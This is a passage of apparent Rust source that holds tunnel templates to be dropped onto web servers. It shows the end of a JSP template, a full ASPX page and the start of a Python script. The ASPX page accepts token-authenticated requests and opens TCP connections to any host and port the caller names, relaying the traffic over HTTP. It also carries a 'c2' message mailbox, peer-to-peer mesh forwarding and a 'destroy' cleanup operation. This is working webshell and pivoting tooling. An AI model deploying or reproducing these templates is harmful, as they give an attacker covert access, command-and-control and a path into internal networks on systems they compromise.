    if (limit < 1) limit = 1;
    if (limit > 64) limit = 64;
    synchronized (MAILLOCK) {
        DswMailState state = dswMailLoad(base);
        dswMailSave(base, state);
        StringBuilder sb = new StringBuilder();
        sb.append("{\"ok\":true,\"messages\":[");
        int sent = 0;
        for (int i = 0; i < state.msgs.size(); i++) {
            DswMailMsg m = state.msgs.get(i);
            if (m.id <= after) continue;
            if (sent >= limit) break;
            if (sent > 0) sb.append(',');
            sb.append("{\"id\":").append(m.id).append(",\"data\":\"")
              .append(jsonEsc(m.data)).append("\"}");
            sent++;
        }
        sb.append("],\"next\":").append(state.next).append("}");
        out.print(sb.toString());
    }
    return;
}
if (op.equals("c2_clear")) {
    response.setContentType("application/json");
    synchronized (MAILLOCK) {
        DswMailState state = dswMailLoad(base);
        state.msgs.clear();
        boolean ok = dswMailSave(base, state);
        out.print("{\"ok\":" + ok + "}");
    }
    return;
}
if (!op.equals("pull")) {
    response.setStatus(400);
    response.setContentType("text/plain");
    out.print("BAD_OP");
    return;
}
int maxMs = 15000;
try {
    String ms = request.getParameter("max_ms");
    if (ms != null) maxMs = Integer.parseInt(ms);
} catch (Exception e) {}
if (maxMs < 200) maxMs = 200;
if (maxMs > 30000) maxMs = 30000;
long cursor = 0L;
try {
    String cs = request.getParameter("cursor");
    if (cs != null) cursor = Math.max(0L, Long.parseLong(cs.trim()));
} catch (Exception e) {}
new File(base + ".stop").delete();
long persistGen;
try {
    persistGen = dswPersistentBegin(cursor);
} catch (DswCursorMismatch e) {
    response.setStatus(409);
    response.setContentType("text/plain");
    out.print("DAEMON_CURSOR_ERR");
    return;
}
response.setContentType("application/octet-stream");
ServletOutputStream so = response.getOutputStream();
so.flush();
dswPersistentLoop(base, cursor, maxMs, persistGen, so);
so.flush();
return;
%>"###;

const ASPX_TUNNEL_TEMPLATE: &str = r###"<%@ Page Language="C#" ValidateRequest="false" %><%@ Import Namespace="System" %><%@ Import Namespace="System.IO" %><%@ Import Namespace="System.Net" %><%@ Import Namespace="System.Net.Sockets" %><%@ Import Namespace="System.Security.Cryptography" %><%@ Import Namespace="System.Text" %><%@ Import Namespace="System.Collections.Generic" %><%@ Import Namespace="System.Threading" %><%@ Import Namespace="System.Web" %><%@ Import Namespace="System.Text.RegularExpressions" %><script runat="server">
static readonly string TOKEN_HASH = "__TOKEN_HASH__";
const int DSW_MAX_FRAME = 16384;
const int DSW_INIT_WIN = 262144;
const int DSW_MAX_PUSH = 1048576;
const int DSW_MBOX_MAX_MESSAGES = 64;
const int DSW_MBOX_MAX_BYTES = 1048576;
const int DSW_MBOX_MAX_MESSAGE = 262144;
const int DSW_MBOX_TTL_SECS = 300;
static readonly object DswQLock = new object();
static readonly object DswMailLock = new object();

static string DswQBase() {
    return Path.Combine(Path.GetTempPath(), "dsw_t_" + TOKEN_HASH.Substring(0, 24));
}
static string DswToHex(byte[] data) {
    StringBuilder sb = new StringBuilder(data.Length * 2);
    for (int i = 0; i < data.Length; i++) sb.Append(data[i].ToString("x2"));
    return sb.ToString();
}
static bool DswAuth(string token) {
    if (string.IsNullOrEmpty(token)) return false;
    using (SHA256 sha = SHA256.Create()) {
        string got = DswToHex(sha.ComputeHash(Encoding.UTF8.GetBytes(token)));
        byte[] a = Encoding.ASCII.GetBytes(got);
        byte[] b = Encoding.ASCII.GetBytes(TOKEN_HASH);
        int diff = a.Length ^ b.Length;
        int n = Math.Min(a.Length, b.Length);
        for (int i = 0; i < n; i++) diff |= a[i] ^ b[i];
        return diff == 0;
    }
}
static bool DswAppendQueue(string basePath, byte[] data) {
    lock (DswQLock) {
        try {
            using (FileStream fs = new FileStream(basePath, FileMode.Append, FileAccess.Write, FileShare.ReadWrite)) {
                fs.Write(data, 0, data.Length);
            }
            return true;
        } catch (Exception) { return false; }
    }
}
static byte[] DswTakeQueue(string basePath) {
    lock (DswQLock) {
        try {
            if (!File.Exists(basePath)) return new byte[0];
            byte[] data = File.ReadAllBytes(basePath);
            File.WriteAllBytes(basePath, new byte[0]);
            return data;
        } catch (Exception) { return new byte[0]; }
    }
}
class DswMailMsg {
    public long Id;
    public long Ts;
    public string Data;
    public DswMailMsg(long id, long ts, string data) { Id = id; Ts = ts; Data = data; }
}
class DswMailState {
    public long Next = 1;
    public List<DswMailMsg> Msgs = new List<DswMailMsg>();
}
static long DswNowSecs() {
    return (long)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds;
}
static DswMailState DswMailLoad(string basePath) {
    DswMailState state = new DswMailState();
    try {
        string file = basePath + ".mailbox";
        if (!File.Exists(file)) return state;
        string[] lines = File.ReadAllLines(file, Encoding.UTF8);
        bool first = true;
        List<DswMailMsg> raw = new List<DswMailMsg>();
        for (int i = 0; i < lines.Length; i++) {
            string line = lines[i];
            if (first) {
                first = false;
                long parsed;
                if (long.TryParse(line.Trim(), out parsed) && parsed >= 1) state.Next = parsed;
                continue;
            }
            if (line.Length == 0) continue;
            string[] parts = line.Split(new char[] { '|' }, 3);
            if (parts.Length != 3) continue;
            long id;
            long ts;
            if (long.TryParse(parts[0], out id) && long.TryParse(parts[1], out ts)) {
                raw.Add(new DswMailMsg(id, ts, parts[2]));
            }
        }
        long now = DswNowSecs();
        long bytes = 0;
        for (int i = 0; i < raw.Count; i++) {
            DswMailMsg m = raw[i];
            if (now - m.Ts > DSW_MBOX_TTL_SECS) continue;
            state.Msgs.Add(m);
            bytes += ((long)m.Data.Length * 3L) / 4L;
        }
        while (state.Msgs.Count > DSW_MBOX_MAX_MESSAGES || bytes > DSW_MBOX_MAX_BYTES) {
            DswMailMsg old = state.Msgs[0];
            state.Msgs.RemoveAt(0);
            bytes -= ((long)old.Data.Length * 3L) / 4L;
        }
    } catch (Exception) {}
    return state;
}
static bool DswMailSave(string basePath, DswMailState state) {
    string tmp = basePath + ".mailbox.tmp";
    string target = basePath + ".mailbox";
    try {
        StringBuilder sb = new StringBuilder();
        sb.Append(state.Next).Append('\n');
        for (int i = 0; i < state.Msgs.Count; i++) {
            DswMailMsg m = state.Msgs[i];
            sb.Append(m.Id).Append('|').Append(m.Ts).Append('|').Append(m.Data).Append('\n');
        }
        File.WriteAllText(tmp, sb.ToString(), new UTF8Encoding(false));
        if (File.Exists(target)) File.Delete(target);
        File.Move(tmp, target);
        return true;
    } catch (Exception) { return false; }
}
static int DswReadI32(byte[] b, int off) {
    return ((b[off] & 255) << 24) | ((b[off + 1] & 255) << 16)
        | ((b[off + 2] & 255) << 8) | (b[off + 3] & 255);
}
static long DswReadU32(byte[] b, int off) {
    return ((long)(uint)DswReadI32(b, off)) & 0xffffffffL;
}
static void DswPutU32(List<byte> buf, long value) {
    uint v = (uint)value;
    buf.Add((byte)((v >> 24) & 255));
    buf.Add((byte)((v >> 16) & 255));
    buf.Add((byte)((v >> 8) & 255));
    buf.Add((byte)(v & 255));
}
static byte[] DswU32(long value) {
    byte[] b = new byte[4];
    uint v = (uint)value;
    b[0] = (byte)((v >> 24) & 255);
    b[1] = (byte)((v >> 16) & 255);
    b[2] = (byte)((v >> 8) & 255);
    b[3] = (byte)(v & 255);
    return b;
}
static void DswEnc(List<byte> buf, byte[] tid, int typ, int sid, int seq, byte[] payload) {
    buf.Add(1); buf.Add((byte)typ); buf.Add(0); buf.Add(0);
    if (tid != null && tid.Length == 8) buf.AddRange(tid); else buf.AddRange(new byte[8]);
    DswPutU32(buf, sid);
    DswPutU32(buf, seq);
    DswPutU32(buf, payload == null ? 0 : payload.Length);
    if (payload != null && payload.Length > 0) buf.AddRange(payload);
}
static byte[] DswConcat(byte[] a, byte[] b) {
    if (a == null || a.Length == 0) return b;
    if (b == null || b.Length == 0) return a;
    byte[] o = new byte[a.Length + b.Length];
    Array.Copy(a, 0, o, 0, a.Length);
    Array.Copy(b, 0, o, a.Length, b.Length);
    return o;
}
static bool DswBadTarget(string target) {
    if (string.IsNullOrEmpty(target)) return true;
    for (int i = 0; i < target.Length; i++) {
        char c = target[i];
        if (c <= 31 || char.IsWhiteSpace(c)) return true;
    }
    return false;
}
class DswStream {
    public Socket Sock;
    public byte[] Tid;
    public int Sid;
    public int Seq = 1;
    public long SendWindow;
    public long RecvWindow = DSW_INIT_WIN;
    public long Acked = 0;
    public MemoryStream Out = new MemoryStream();
    public bool ClientFin = false;
    public bool TargetFin = false;
    public bool Shut = false;
    public DswStream(Socket sock, byte[] tid, int sid, long sendWindow) {
        Sock = sock; Tid = tid; Sid = sid; SendWindow = sendWindow;
    }
    public void Close() {
        try { Sock.Close(); } catch (Exception) {}
    }
}
static DswStream DswOpenTarget(string target, byte[] tid, int sid, long pw) {
    string host;
    int port;
    try {
        if (target.StartsWith("[")) {
            int end = target.IndexOf(']');
            if (end <= 0) return null;
            host = target.Substring(1, end - 1);
            port = int.Parse(target.Substring(end + 2));
        } else {
            int idx = target.LastIndexOf(':');
            if (idx <= 0) return null;
            host = target.Substring(0, idx);
            port = int.Parse(target.Substring(idx + 1));
        }
        if (string.IsNullOrEmpty(host) || port <= 0 || port > 65535) return null;
        IPAddress[] addrs = Dns.GetHostAddresses(host);
        for (int i = 0; i < addrs.Length; i++) {
            Socket s = new Socket(addrs[i].AddressFamily, SocketType.Stream, ProtocolType.Tcp);
            try {
                IAsyncResult ar = s.BeginConnect(addrs[i], port, null, null);
                if (!ar.AsyncWaitHandle.WaitOne(5000, false)) { s.Close(); continue; }
                s.EndConnect(ar);
                s.Blocking = false;
                return new DswStream(s, tid, sid, pw);
            } catch (Exception) {
                try { s.Close(); } catch (Exception) {}
            }
        }
        return null;
    } catch (Exception) { return null; }
}
static string DswJsonStr(string text) {
    if (text == null) return "";
    StringBuilder sb = new StringBuilder();
    for (int i = 0; i < text.Length; i++) {
        char c = text[i];
        if (c == '"' || c == '\\') sb.Append('\\').Append(c);
        else if (c == '\n') sb.Append("\\n");
        else if (c == '\r') sb.Append("\\r");
        else if (c == '\t') sb.Append("\\t");
        else if (c >= 32) sb.Append(c);
    }
    return sb.ToString();
}
static string DswEnv(string name) {
    string v = Environment.GetEnvironmentVariable(name);
    return v == null ? "" : v.Trim();
}
static string DswMeshConfigText() {
    string node = DswEnv("DSW_MESH_NODE");
    string path = DswEnv("DSW_MESH_CONFIG");
    if (node.Length == 0 || path.Length == 0) return null;
    try {
        if (!File.Exists(path)) return null;
        return File.ReadAllText(path, Encoding.UTF8);
    } catch (Exception) { return null; }
}
static string DswMeshSecret(string text) {
    Match m = Regex.Match(text, "\"secret\"\\s*:\\s*\"([^\"]+)\"");
    return m.Success ? m.Groups[1].Value : "";
}
static Dictionary<string, string> DswMeshPeers(string text) {
    Dictionary<string, string> map = new Dictionary<string, string>();
    Match block = Regex.Match(text, "\"peers\"\\s*:\\s*\\{([^}]*)\\}");
    if (block.Success) {
        foreach (Match m in Regex.Matches(block.Groups[1].Value, "\"([^\"]+)\"\\s*:\\s*\"([^\"]+)\"")) {
            map[m.Groups[1].Value] = m.Groups[2].Value;
        }
    }
    return map;
}
static string DswMeshHmac(string secret, string message) {
    using (HMACSHA256 h = new HMACSHA256(Encoding.UTF8.GetBytes(secret))) {
        byte[] hash = h.ComputeHash(Encoding.UTF8.GetBytes(message));
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < hash.Length; i++) sb.Append(hash[i].ToString("x2"));
        return sb.ToString();
    }
}
static bool DswConstEquals(string a, string b) {
    if (a == null || b == null) return false;
    byte[] ba = Encoding.UTF8.GetBytes(a);
    byte[] bb = Encoding.UTF8.GetBytes(b);
    int diff = ba.Length ^ bb.Length;
    int n = Math.Min(ba.Length, bb.Length);
    for (int i = 0; i < n; i++) diff |= ba[i] ^ bb[i];
    return diff == 0;
}
static void DswMeshForward(string peerUrl, string selfNode, string secret, string owner, HttpRequest request, HttpResponse response) {
    try {
        Uri uri = new Uri(peerUrl);
        if (uri.Scheme != "http" && uri.Scheme != "https") throw new Exception("bad scheme");
        string origQuery = request.Url.Query;
        string target = uri.AbsolutePath + (string.IsNullOrEmpty(origQuery) ? "" : origQuery);
        string method = (request.HttpMethod ?? "GET").ToUpperInvariant();
        byte[] body = new byte[0];
        if (method == "POST") {
            using (MemoryStream ms = new MemoryStream()) {
                byte[] buf = new byte[8192];
                int n;
                while ((n = request.InputStream.Read(buf, 0, buf.Length)) > 0) ms.Write(buf, 0, n);
                body = ms.ToArray();
            }
        }
        long ts = DswNowSecs();
        string sig = DswMeshHmac(secret, method + "\n" + target + "\n" + ts + "\n" + selfNode);
        string fullUrl = uri.Scheme + "://" + uri.Authority + target;
        HttpWebRequest wr = (HttpWebRequest)WebRequest.Create(fullUrl);
        wr.Method = method;
        wr.AllowAutoRedirect = false;
        wr.Timeout = 30000;
        wr.ReadWriteTimeout = 30000;
        wr.KeepAlive = false;
        wr.ProtocolVersion = HttpVersion.Version10;
        wr.Headers["X-DSW-Mesh-Node"] = owner;
        wr.Headers["X-DSW-Mesh-From"] = selfNode;
        wr.Headers["X-DSW-Mesh-Ts"] = ts.ToString();
        wr.Headers["X-DSW-Mesh-Sig"] = sig;
        string tok = request.Headers["X-DSW-Tunnel-Token"];
        if (!string.IsNullOrEmpty(tok)) wr.Headers["X-DSW-Tunnel-Token"] = tok;
        string ct = request.ContentType;
        if (!string.IsNullOrEmpty(ct)) wr.ContentType = ct;
        if (method == "POST") {
            wr.ContentLength = body.Length;
            using (Stream rs = wr.GetRequestStream()) rs.Write(body, 0, body.Length);
        }
        HttpWebResponse resp = null;
        try {
            resp = (HttpWebResponse)wr.GetResponse();
        } catch (WebException we) {
            resp = we.Response as HttpWebResponse;
            if (resp == null) throw;
        }
        try {
            response.StatusCode = (int)resp.StatusCode;
            bool gotOwner = false;
            string[] keys = resp.Headers.AllKeys;
            for (int i = 0; i < keys.Length; i++) {
                string name = keys[i];
                if (string.IsNullOrEmpty(name)) continue;
                string lower = name.ToLowerInvariant();
                if (lower == "connection" || lower == "transfer-encoding" || lower == "content-length"
                    || lower == "keep-alive" || lower == "server" || lower == "date"
                    || lower == "x-powered-by") continue;
                if (lower == "x-dsw-mesh-node") gotOwner = true;
                response.AddHeader(name, resp.Headers[name]);
            }
            if (!gotOwner) response.AddHeader("X-DSW-Mesh-Node", owner);
            response.AddHeader("Cache-Control", "no-store");
            response.AddHeader("X-Accel-Buffering", "no");
            using (Stream src = resp.GetResponseStream()) {
                if (src != null) {
                    byte[] buf = new byte[8192];
                    int n;
                    while ((n = src.Read(buf, 0, buf.Length)) > 0) {
                        response.OutputStream.Write(buf, 0, n);
                        response.OutputStream.Flush();
                    }
                }
            }
            response.Flush();
        } finally {
            resp.Close();
        }
    } catch (Exception) {
        try {
            response.Clear();
            response.StatusCode = 502;
            response.AddHeader("X-DSW-Mesh-Node", selfNode);
            response.ContentType = "text/plain";
            response.Write("MESH_PEER_UNAVAILABLE");
        } catch (Exception) {}
    }
}
void DswProcess() {
    string tk = Request.Headers["X-DSW-Tunnel-Token"];
    if (!DswAuth(tk)) {
        Response.StatusCode = 403;
        Response.ContentType = "text/plain";
        Response.Write("AUTH_FAIL");
        return;
    }
    string op = Request.QueryString["op"];
    if (string.IsNullOrEmpty(op)) op = "ping";
    string basePath = DswQBase();
    Response.AddHeader("Cache-Control", "no-store");
    Response.AddHeader("X-Accel-Buffering", "no");
    string dswMeshNode = DswEnv("DSW_MESH_NODE");
    string dswMeshText = DswMeshConfigText();
    if (dswMeshNode.Length > 0 && dswMeshText != null) {
        string dswMeshSecret = DswMeshSecret(dswMeshText);
        if (dswMeshSecret.Length > 0) {
            string dswMeshFrom = (Request.Headers["X-DSW-Mesh-From"] ?? "").Trim();
            if (dswMeshFrom.Length > 0) {
                string dswMeshTs = (Request.Headers["X-DSW-Mesh-Ts"] ?? "").Trim();
                string dswMeshSig = (Request.Headers["X-DSW-Mesh-Sig"] ?? "").Trim();
                string dswMeshMethod = (Request.HttpMethod ?? "GET").ToUpperInvariant();
                string dswMeshUri = Request.Url.PathAndQuery;
                string dswMeshExpect = DswMeshHmac(dswMeshSecret,
                    dswMeshMethod + "\n" + dswMeshUri + "\n" + dswMeshTs + "\n" + dswMeshFrom);
                long dswMeshTsVal;
                bool dswMeshFresh = long.TryParse(dswMeshTs, out dswMeshTsVal)
                    && Math.Abs(DswNowSecs() - dswMeshTsVal) <= 300;
                if (!dswMeshFresh || !DswConstEquals(dswMeshExpect, dswMeshSig)) {
                    Response.StatusCode = 403;
                    Response.ContentType = "text/plain";
                    Response.Write("MESH_AUTH_FAIL");
                    return;
                }
            }
            string dswOwner = (Request.Headers["X-DSW-Mesh-Node"] ?? "").Trim();
            if (dswOwner.Length > 0 && dswOwner != dswMeshNode) {
                Dictionary<string, string> dswPeers = DswMeshPeers(dswMeshText);
                string dswPeer = dswPeers.ContainsKey(dswOwner) ? dswPeers[dswOwner] : "";
                if (dswPeer.Length == 0 || !dswPeer.Trim().StartsWith("http")) {
                    Response.StatusCode = 502;
                    Response.AddHeader("X-DSW-Mesh-Node", dswMeshNode);
                    Response.ContentType = "text/plain";
                    Response.Write("MESH_PEER_UNAVAILABLE");
                    return;
                }
                DswMeshForward(dswPeer.Trim(), dswMeshNode, dswMeshSecret, dswOwner, Request, Response);
                return;
            }
            Response.AddHeader("X-DSW-Mesh-Node", dswMeshNode);
        }
    }
    if (op == "ping") {
        Response.ContentType = "application/json";
        Response.Write("{\"ok\":true,\"runtime\":\"aspx\"}");
        return;
    }
    if (op == "start") {
        Response.ContentType = "application/json";
        Response.Write("{\"ok\":false,\"error\":\"persistent daemon unavailable\"}");
        return;
    }
    if (op == "resolve") {
        Response.ContentType = "application/json";
        string host = (Request.QueryString["host"] ?? "").Trim();
        if (host.Length == 0 || host.Length > 253 || DswBadTarget(host)) {
            Response.Write("{\"ok\":false,\"error\":\"bad host\"}");
            return;
        }
        List<string> ips = new List<string>();
        try {
            IPAddress[] all = Dns.GetHostAddresses(host);
            for (int i = 0; i < all.Length; i++) {
                string ip = all[i].ToString();
                if (!ips.Contains(ip)) ips.Add(ip);
            }
        } catch (Exception) {}
        StringBuilder sb = new StringBuilder();
        sb.Append("{\"ok\":true,\"ips\":[");
        for (int i = 0; i < ips.Count; i++) {
            if (i > 0) sb.Append(',');
            sb.Append('"').Append(DswJsonStr(ips[i])).Append('"');
        }
        sb.Append("]}");
        Response.Write(sb.ToString());
        return;
    }
    if (op == "probe_stream") {
        Response.ContentType = "application/octet-stream";
        Response.BufferOutput = false;
        Response.BinaryWrite(Encoding.UTF8.GetBytes("DSW_PROBE:0\n"));
        Response.Flush();
        Thread.Sleep(150);
        Response.BinaryWrite(Encoding.UTF8.GetBytes("DSW_PROBE:1\n"));
        Response.Flush();
        return;
    }
    if (op == "push") {
        Response.ContentType = "application/json";
        if (!"POST".Equals(Request.HttpMethod, StringComparison.OrdinalIgnoreCase)) {
            Response.Write("{\"ok\":false,\"error\":\"POST required\"}");
            return;
        }
        MemoryStream ms = new MemoryStream();
        byte[] rbuf = new byte[8192];
        int n;
        int total = 0;
        while ((n = Request.InputStream.Read(rbuf, 0, rbuf.Length)) > 0) {
            total += n;
            if (total > DSW_MAX_PUSH) {
                Response.Write("{\"ok\":false,\"error\":\"too large\"}");
                return;
            }
            ms.Write(rbuf, 0, n);
        }
        byte[] body = ms.ToArray();
        bool ok = DswAppendQueue(basePath, body);
        Response.Write("{\"ok\":" + (ok ? "true" : "false") + ",\"bytes\":" + body.Length + "}");
        return;
    }
    if (op == "stop") {
        Response.ContentType = "application/json";
        try { File.WriteAllText(basePath + ".stop", "1"); } catch (Exception) {}
        Response.Write("{\"ok\":true}");
        return;
    }
    if (op == "destroy") {
        Response.ContentType = "application/json";
        lock (DswQLock) {
            try { if (File.Exists(basePath)) File.Delete(basePath); } catch (Exception) {}
            try { if (File.Exists(basePath + ".stop")) File.Delete(basePath + ".stop"); } catch (Exception) {}
        }
        lock (DswMailLock) {
            try { if (File.Exists(basePath + ".mailbox")) File.Delete(basePath + ".mailbox"); } catch (Exception) {}
            try { if (File.Exists(basePath + ".mailbox.tmp")) File.Delete(basePath + ".mailbox.tmp"); } catch (Exception) {}
            try { if (File.Exists(basePath + ".mailbox.lock")) File.Delete(basePath + ".mailbox.lock"); } catch (Exception) {}
        }
        Response.Write("{\"ok\":true}");
        return;
    }
    if (op == "c2_put") {
        Response.ContentType = "application/json";
        if (!"POST".Equals(Request.HttpMethod, StringComparison.OrdinalIgnoreCase)) {
            Response.Write("{\"ok\":false,\"error\":\"POST required\"}");
            return;
        }
        MemoryStream ms = new MemoryStream();
        byte[] rbuf = new byte[8192];
        int n;
        bool tooLarge = false;
        while ((n = Request.InputStream.Read(rbuf, 0, rbuf.Length)) > 0) {
            if (ms.Length + n > DSW_MBOX_MAX_MESSAGE) { tooLarge = true; break; }
            ms.Write(rbuf, 0, n);
        }
        if (tooLarge) {
            Response.Write("{\"ok\":false,\"error\":\"too large\"}");
            return;
        }
        byte[] body = ms.ToArray();
        if (body.Length == 0) {
            Response.Write("{\"ok\":false,\"error\":\"empty message\"}");
            return;
        }
        lock (DswMailLock) {
            DswMailState state = DswMailLoad(basePath);
            long id = state.Next;
            state.Next = id + 1;
            state.Msgs.Add(new DswMailMsg(id, DswNowSecs(), Convert.ToBase64String(body)));
            long bytes = 0;
            for (int i = 0; i < state.Msgs.Count; i++) {
                bytes += ((long)state.Msgs[i].Data.Length * 3L) / 4L;
            }
            while (state.Msgs.Count > DSW_MBOX_MAX_MESSAGES || bytes > DSW_MBOX_MAX_BYTES) {
                DswMailMsg old = state.Msgs[0];
                state.Msgs.RemoveAt(0);
                bytes -= ((long)old.Data.Length * 3L) / 4L;
            }
            bool ok = DswMailSave(basePath, state);
            Response.Write("{\"ok\":" + (ok ? "true" : "false") + ",\"id\":" + id + ",\"count\":" + state.Msgs.Count + "}");
        }
        return;
    }
    if (op == "c2_get") {
        Response.ContentType = "application/json";
        long after = 0;
        long parsedAfter;
        if (long.TryParse(Request.QueryString["after"], out parsedAfter) && parsedAfter > 0) after = parsedAfter;
        int limit = 16;
        int parsedLimit;
        if (int.TryParse(Request.QueryString["limit"], out parsedLimit)) limit = parsedLimit;
        if (limit < 1) limit = 1;
        if (limit > 64) limit = 64;
        lock (DswMailLock) {
            DswMailState state = DswMailLoad(basePath);
            DswMailSave(basePath, state);
            StringBuilder sb = new StringBuilder();
            sb.Append("{\"ok\":true,\"messages\":[");
            int sent = 0;
            for (int i = 0; i < state.Msgs.Count; i++) {
                DswMailMsg m = state.Msgs[i];
                if (m.Id <= after) continue;
                if (sent >= limit) break;
                if (sent > 0) sb.Append(',');
                sb.Append("{\"id\":").Append(m.Id).Append(",\"data\":\"")
                  .Append(DswJsonStr(m.Data)).Append("\"}");
                sent++;
            }
            sb.Append("],\"next\":").Append(state.Next).Append("}");
            Response.Write(sb.ToString());
        }
        return;
    }
    if (op == "c2_clear") {
        Response.ContentType = "application/json";
        lock (DswMailLock) {
            DswMailState state = DswMailLoad(basePath);
            state.Msgs.Clear();
            bool ok = DswMailSave(basePath, state);
            Response.Write("{\"ok\":" + (ok ? "true" : "false") + "}");
        }
        return;
    }
    if (op != "pull") {
        Response.StatusCode = 400;
        Response.ContentType = "text/plain";
        Response.Write("BAD_OP");
        return;
    }
    int maxMs = 15000;
    int parsedMs = 0;
    if (int.TryParse(Request.QueryString["max_ms"], out parsedMs)) maxMs = parsedMs;
    if (maxMs < 200) maxMs = 200;
    if (maxMs > 30000) maxMs = 30000;
    try { if (File.Exists(basePath + ".stop")) File.Delete(basePath + ".stop"); } catch (Exception) {}
    Response.ContentType = "application/octet-stream";
    Response.BufferOutput = false;
    Response.Flush();
    DateTime deadline = DateTime.UtcNow.AddMilliseconds(maxMs);
    Dictionary<int, DswStream> streams = new Dictionary<int, DswStream>();
    byte[] inbuf = new byte[0];
    bool sawOpen = false;
    while (DateTime.UtcNow < deadline) {
        if (File.Exists(basePath + ".stop")) break;
        byte[] data = DswConcat(inbuf, DswTakeQueue(basePath));
        int off = 0;
        int totalLen = data.Length;
        List<byte> pending = new List<byte>();
        while (totalLen - off >= 24) {
            if ((data[off] & 255) != 1) { off = totalLen; break; }
            int typ = data[off + 1] & 255;
            byte[] tid = new byte[8];
            Array.Copy(data, off + 4, tid, 0, 8);
            int sid = DswReadI32(data, off + 12);
            int seq = DswReadI32(data, off + 16);
            int plen = DswReadI32(data, off + 20);
            if (plen < 0 || plen > 65536 || off + 24 + plen > totalLen) break;
            byte[] payload = new byte[plen];
            Array.Copy(data, off + 24, payload, 0, plen);
            off += 24 + plen;
            if (typ == 7) { DswEnc(pending, tid, 7, 0, 0, null); continue; }
            if (typ == 1) {
                sawOpen = true;
                if (streams.ContainsKey(sid) || plen < 4) { DswEnc(pending, tid, 6, sid, 0, null); continue; }
                long pw = DswReadU32(payload, 0);
                string target = Encoding.UTF8.GetString(payload, 4, plen - 4).Trim();
                if (DswBadTarget(target)) { DswEnc(pending, tid, 6, sid, 0, null); continue; }
                DswStream opened = DswOpenTarget(target, tid, sid, pw);
                if (opened == null) { DswEnc(pending, tid, 6, sid, 0, null); continue; }
                streams[sid] = opened;
                DswEnc(pending, tid, 2, sid, 0, DswU32(DSW_INIT_WIN));
                continue;
            }
            if (!streams.ContainsKey(sid)) continue;
            DswStream st = streams[sid];
            if (typ == 3) {
                st.RecvWindow -= plen;
                st.Out.Write(payload, 0, plen);
            } else if (typ == 4 && plen == 4) {
                st.SendWindow += DswReadU32(payload, 0);
            } else if (typ == 5) {
                st.ClientFin = true;
            } else if (typ == 6) {
                st.Close();
                streams.Remove(sid);
            }
        }
        if (off < totalLen) {
            byte[] rest = new byte[totalLen - off];
            Array.Copy(data, off, rest, 0, rest.Length);
            inbuf = rest;
        } else inbuf = new byte[0];
        List<int> keys = new List<int>(streams.Keys);
        for (int ki = 0; ki < keys.Count; ki++) {
            int sid = keys[ki];
            if (!streams.ContainsKey(sid)) continue;
            DswStream st = streams[sid];
            if (st.Out.Length > 0) {
                byte[] arr = st.Out.ToArray();
                try {
                    int written = st.Sock.Send(arr, 0, arr.Length, SocketFlags.None);
                    if (written > 0) {
                        st.Out.SetLength(0);
                        if (written < arr.Length) st.Out.Write(arr, written, arr.Length - written);
                        st.Acked += written;
                        if (st.Acked >= DSW_INIT_WIN / 2) {
                            long delta = st.Acked;
                            st.Acked = 0;
                            st.RecvWindow += delta;
                            DswEnc(pending, st.Tid, 4, st.Sid, 0, DswU32(delta));
                        }
                    }
                } catch (SocketException se) {
                    if (se.SocketErrorCode != SocketError.WouldBlock) {
                        DswEnc(pending, st.Tid, 6, st.Sid, 0, null);
                        st.Close();
                        streams.Remove(sid);
                        continue;
                    }
                }
            }
            if (st.ClientFin && st.Out.Length == 0 && !st.Shut) {
                try { st.Sock.Shutdown(SocketShutdown.Send); } catch (Exception) {}
                st.Shut = true;
            }
            if (!st.TargetFin && st.SendWindow > 0) {
                int want = (int)Math.Min(DSW_MAX_FRAME, st.SendWindow);
                byte[] rbuf = new byte[want];
                try {
                    int got = st.Sock.Receive(rbuf, 0, want, SocketFlags.None);
                    if (got == 0) {
                        DswEnc(pending, st.Tid, 5, st.Sid, st.Seq++, null);
                        st.TargetFin = true;
                    } else if (got > 0) {
                        st.SendWindow -= got;
                        byte[] chunk = new byte[got];
                        Array.Copy(rbuf, chunk, got);
                        DswEnc(pending, st.Tid, 3, st.Sid, st.Seq++, chunk);
                    }
                } catch (SocketException se) {
                    if (se.SocketErrorCode != SocketError.WouldBlock) {
                        DswEnc(pending, st.Tid, 6, st.Sid, 0, null);
                        st.Close();
                        streams.Remove(sid);
                        continue;
                    }
                }
            }
            if (st.TargetFin && st.ClientFin && st.Out.Length == 0) {
                st.Close();
                streams.Remove(sid);
            }
        }
        if (pending.Count > 0) {
            Response.BinaryWrite(pending.ToArray());
            Response.Flush();
        }
        if (sawOpen && streams.Count == 0) break;
        Thread.Sleep(10);
    }
    foreach (KeyValuePair<int, DswStream> kv in streams) kv.Value.Close();
    Response.Flush();
}
</script><% DswProcess(); %>"###;

const PYTHON_TUNNEL_TEMPLATE: &str = r###"#!/usr/bin/env python3
import sys, os, json, time, socket, select, struct, hashlib, hmac, tempfile, ipaddress, fcntl, base64, subprocess, ssl, http.server, threading
from urllib.parse import parse_qs, urlparse

HASH = "__TOKEN_HASH__"
MAX_FRAME = 16384
INIT_WIN = 262144
QUEUE = os.path.join(tempfile.gettempdir(), "dsw_t_" + HASH[:24])
STOP = QUEUE + ".stop"
MBOX = QUEUE + ".mailbox"
MBOX_TMP = MBOX + ".tmp"
MBOX_LOCK = MBOX + ".lock"
DAEMON = QUEUE + ".daemon"
DAEMON_TMP = DAEMON + ".tmp"
DAEMON_LOCK = DAEMON + ".lock"
DAEMON_STOP = QUEUE + ".daemon.stop"
MBOX_MAX_MESSAGES = 64
MBOX_MAX_BYTES = 1048576
MBOX_MAX_MESSAGE = 262144
MBOX_TTL_SECS = 300

def q_write(data):
    try:
        with open(QUEUE, "a+b") as f:
            fcntl.flock(f, fcntl.LOCK_EX)
            f.seek(0, os.SEEK_END)
            f.write(data)
            f.flush()
            fcntl.flock(f, fcntl.LOCK_UN)
        return True
    except OSError:
        return False

def q_take():
    try:
        with open(QUEUE, "a+b") as f:
            fcntl.flock(f, fcntl.LOCK_EX)
            f.seek(0)
            data = f.read()
            f.seek(0)
            f.truncate(0)
            f.flush()
            fcntl.flock(f, fcntl.LOCK_UN)
            return data
    except OSError:
        return b""

def c2_load():
    try:
        with open(MBOX, "r", encoding="utf-8") as f:
            raw = f.read()
    except OSError:
        raw = ""
    next_id = 1
    msgs = []
    if raw:
        try:
            state = json.loads(raw)
        except Exception:
            state = None
        if isinstance(state, dict):
            try:
                next_id = max(1, int(state.get("next", 1)))
            except Exception:
                next_id = 1
            items = state.get("messages")
            if isinstance(items, list):
                for item in items:
